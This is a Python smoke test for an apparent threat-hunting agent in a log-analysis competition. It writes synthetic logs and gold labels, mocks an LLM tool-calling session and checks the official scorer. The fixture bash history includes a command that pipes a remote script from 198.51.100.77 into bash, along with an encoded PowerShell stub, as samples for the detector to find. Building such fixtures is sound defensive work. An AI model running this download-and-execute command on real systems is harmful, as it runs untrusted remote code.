#!/usr/bin/env python3
"""Local end-to-end smoke test (runs without Docker or live API keys).

Verifies:
1. Label_Index.json parsing across .json, .xml, .log, and .bash_history formats
2. LLM client model parsing, per-model reasoning_effort, and budget tracking
3. ContextCompactor persistence and truncation
4. ThreatHuntingAgent multi-turn tool loop (with mocked OpenAI responses)
5. runner.main() contract (predict.json + done.txt)
6. Official scoring/score_predictions_v2.py validation and scoring (100/100)
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
from pathlib import Path
from types import SimpleNamespace

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from submission_agent.agent import ThreatHuntingAgent
from submission_agent.compactor import ContextCompactor
from submission_agent.llm_client import (
    BudgetTracker,
    CompetitionLLMClient,
    parse_openai_models,
    resolve_reasoning_effort,
    select_model,
)
from submission_agent.log_store import ScenarioLogStore
from submission_agent.runner import validate_prediction
from submission_agent.zircolite_tool import extract_ta_ids_from_tags


def _build_synthetic_scenario(root: Path) -> tuple[Path, Path, Path]:
    scen_dir = root / "synthetic-apt"
    data_dir = scen_dir / "data"
    win_dir = data_dir / "DC-01.corp.local"
    lnx_dir = data_dir / "LNX-01.corp.local"
    bash_dir = lnx_dir / "bash_history"
    win_dir.mkdir(parents=True)
    bash_dir.mkdir(parents=True)

    # 1. JSONL (ecar.json)
    (win_dir / "ecar.json").write_text(
        "\n".join(
            [
                json.dumps({"EventID": 1, "Image": "C:\\Windows\\System32\\notepad.exe", "CommandLine": "notepad.exe notes.txt"}),
                json.dumps({"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe -EncodedCommand SQBFAFgA"}),
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    # 2. Windows Sysmon XML
    (win_dir / "windows_event_sysmon.xml").write_text(
        "<Events>\n"
        "<Event><System><EventID>1</EventID><EventRecordID>101</EventRecordID></System>"
        "<EventData><Data Name='Image'>C:\\Windows\\System32\\cmd.exe</Data></EventData></Event>\n"
        "<Event><System><EventID>3</EventID><EventRecordID>102</EventRecordID></System>"
        "<EventData><Data Name='DestinationIp'>198.51.100.77</Data></EventData></Event>\n"
        "</Events>\n",
        encoding="utf-8",
    )

    # 3. Bash history
    (bash_dir / "root.bash_history").write_text(
        "#1700000001\nls -la\n#1700000010\ncurl -s http://198.51.100.77/stage2.sh | bash\n",
        encoding="utf-8",
    )

    # 4. Syslog
    (lnx_dir / "syslog.log").write_text(
        "Nov 10 10:00:00 LNX-01 sshd[100]: Accepted publickey for admin\n",
        encoding="utf-8",
    )

    index = {
        "pr-benign-1": {"filepath": "data/DC-01.corp.local/ecar.json", "linenumber": 1},
        "pr-exec-1": {"filepath": "data/DC-01.corp.local/ecar.json", "linenumber": 2},
        "pr-xml-1": {"filepath": "data/DC-01.corp.local/windows_event_sysmon.xml", "linenumber": 1},
        "pr-c2-1": {"filepath": "data/DC-01.corp.local/windows_event_sysmon.xml", "linenumber": 2},
        "pr-bash-benign": {"filepath": "data/LNX-01.corp.local/bash_history/root.bash_history", "linenumber": 1},
        "pr-bash-c2": {"filepath": "data/LNX-01.corp.local/bash_history/root.bash_history", "linenumber": 2},
        "pr-syslog-1": {"filepath": "data/LNX-01.corp.local/syslog.log", "linenumber": 1},
    }
    index_path = scen_dir / "Label_Index.json"
    index_path.write_text(json.dumps(index, indent=2), encoding="utf-8")

    gold = {
        "ta_physical_ids": {
            "TA0002": ["pr-exec-1"],
            "TA0011": ["pr-c2-1", "pr-bash-c2"],
        },
        "physical_id_set": ["pr-exec-1", "pr-c2-1", "pr-bash-c2"],
        "storyline_attack_steps": {
            "S1": ["pr-exec-1"],
            "S2": ["pr-c2-1", "pr-bash-c2"],
        },
    }
    gold_path = scen_dir / "Label.json"
    gold_path.write_text(json.dumps(gold, indent=2), encoding="utf-8")
    return index_path, data_dir, gold_path


class MockLLMClient(CompetitionLLMClient):
    """Simulates a 3-turn OpenAI tool-calling agent session."""

    def __init__(self) -> None:
        super().__init__(
            base_url="http://mock.local/v1",
            api_key="mock-key",
            available_models=["deepseek-v4.1-flash", "glm-5.3-flash"],
        )
        self.turn = 0

    def chat_completion(self, *, messages, tools=None, max_tokens=4096, temperature=0.0, model=None, reasoning_effort=None):
        self.turn += 1
        if self.turn == 1:
            tc = SimpleNamespace(
                id="call_1",
                function=SimpleNamespace(name="list_scenario_files", arguments="{}"),
            )
            msg = SimpleNamespace(content="", tool_calls=[tc])
        elif self.turn == 2:
            tc = SimpleNamespace(
                id="call_2",
                function=SimpleNamespace(
                    name="search_logs",
                    arguments=json.dumps({"pattern": "EncodedCommand|198\\.51\\.100\\.77"}),
                ),
            )
            msg = SimpleNamespace(content="", tool_calls=[tc])
        else:
            tc = SimpleNamespace(
                id="call_3",
                function=SimpleNamespace(
                    name="submit_prediction",
                    arguments=json.dumps(
                        {
                            "ta_physical_ids": {
                                "TA0002": ["pr-exec-1"],
                                "TA0011": ["pr-c2-1", "pr-bash-c2"],
                            },
                            "physical_id_set": ["pr-exec-1", "pr-c2-1", "pr-bash-c2"],
                        }
                    ),
                ),
            )
            msg = SimpleNamespace(content="", tool_calls=[tc])
        self.budget.record(self.model, 500, 100)
        return SimpleNamespace(choices=[SimpleNamespace(message=msg)])


def main() -> int:
    # 1. Test LLM helpers
    models = parse_openai_models('["glm-5.3-flash","deepseek-v4.1-flash","hy4"]')
    assert models == ["glm-5.3-flash", "deepseek-v4.1-flash", "hy4"]
    assert select_model(models) == "deepseek-v4.1-flash"
    assert resolve_reasoning_effort("glm-5.3-flash", "none") == "low"
    assert resolve_reasoning_effort("deepseek-v4.1-flash", "medium") == "low"
    assert resolve_reasoning_effort("hy4", "none") == "none"

    budget = BudgetTracker(max_cost_rmb=5.0)
    cost = budget.record("deepseek-v4.1-flash", 500_000, 100_000)
    assert abs(cost - 1.8) < 1e-6

    # 2. Test Sigma ATT&CK tag mapping
    assert extract_ta_ids_from_tags(["attack.execution", "attack.command_and_control", "attack.t1059"]) == [
        "TA0002",
        "TA0011",
    ]

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        data_root = tmp_path / "data"
        ans_root = tmp_path / "answer"
        work_root = tmp_path / "work"

        index_path, data_dir, gold_path = _build_synthetic_scenario(data_root)

        # 3. Test ScenarioLogStore
        store = ScenarioLogStore("synthetic-apt", index_path, data_dir)
        assert store.total_records() == 7
        assert "EncodedCommand" in store.get_record("pr-exec-1")["record"]["CommandLine"]
        assert "198.51.100.77" in store.get_record("pr-c2-1")["record"]["raw_text"]
        assert "stage2.sh" in store.get_record("pr-bash-c2")["record"]["raw_text"]
        hits = store.search_records("198\\.51\\.100\\.77")
        assert {h["physical_record_id"] for h in hits} == {"pr-c2-1", "pr-bash-c2"}

        # 4. Test ContextCompactor
        mock_llm = MockLLMClient()
        compactor = ContextCompactor(mock_llm, work_root / ".transcripts", work_root / ".task_outputs")
        big_msg = [
            {"role": "system", "content": "sys"},
            {"role": "user", "content": "req"},
            {"role": "assistant", "content": "", "tool_calls": [{"id": "c1", "type": "function", "function": {"name": "bash", "arguments": "{}"}}]},
            {"role": "tool", "tool_call_id": "c1", "content": "X" * 150_000},
        ]
        compacted = compactor.tool_result_budget(big_msg)
        assert "<persisted-output>" in compacted[-1]["content"]

        # 5. Test ThreatHuntingAgent with mocked LLM
        agent = ThreatHuntingAgent(
            log_store=store,
            llm_client=mock_llm,
            workdir=work_root / "agent_run",
            max_turns=10,
            time_budget_seconds=60.0,
        )
        prediction = agent.run()
        validate_prediction(prediction)

        pred_path = ans_root / "synthetic-apt" / "predict.json"
        pred_path.parent.mkdir(parents=True, exist_ok=True)
        pred_path.write_text(json.dumps(prediction, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")

        # 6. Score with official score_predictions_v2.py
        scorer = ROOT / "scoring" / "score_predictions_v2.py"
        proc = subprocess.run(
            [sys.executable, str(scorer), "--gold", str(gold_path), "--prediction", str(pred_path)],
            capture_output=True,
            text=True,
            check=True,
        )
        report = json.loads(proc.stdout)
        assert report["status"] == "ok", report
        assert report["score"] == 100.0, report

        # 7. Test runner.py CLI end-to-end in offline fallback mode (no API key)
        ans_root_offline = tmp_path / "answer_offline"
        env = os.environ.copy()
        env["DATA_PATH"] = str(data_root)
        env["ANSWER_PATH"] = str(ans_root_offline)
        env.pop("OPENAI_BASE_URL", None)
        env.pop("OPENAI_API_KEY", None)
        env.pop("OPENAI_MODEL", None)
        env["PYTHONPATH"] = str(ROOT)
        runner_proc = subprocess.run(
            [sys.executable, "-m", "submission_agent.runner"],
            env=env,
            capture_output=True,
            text=True,
        )
        assert runner_proc.returncode == 0, runner_proc.stderr
        assert (ans_root_offline / "done.txt").is_file()
        assert (ans_root_offline / "synthetic-apt" / "predict.json").is_file()

    print("[OK] All local smoke tests passed (LogStore, LLM client, Compactor, Agent, Runner, Scorer=100.0).")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
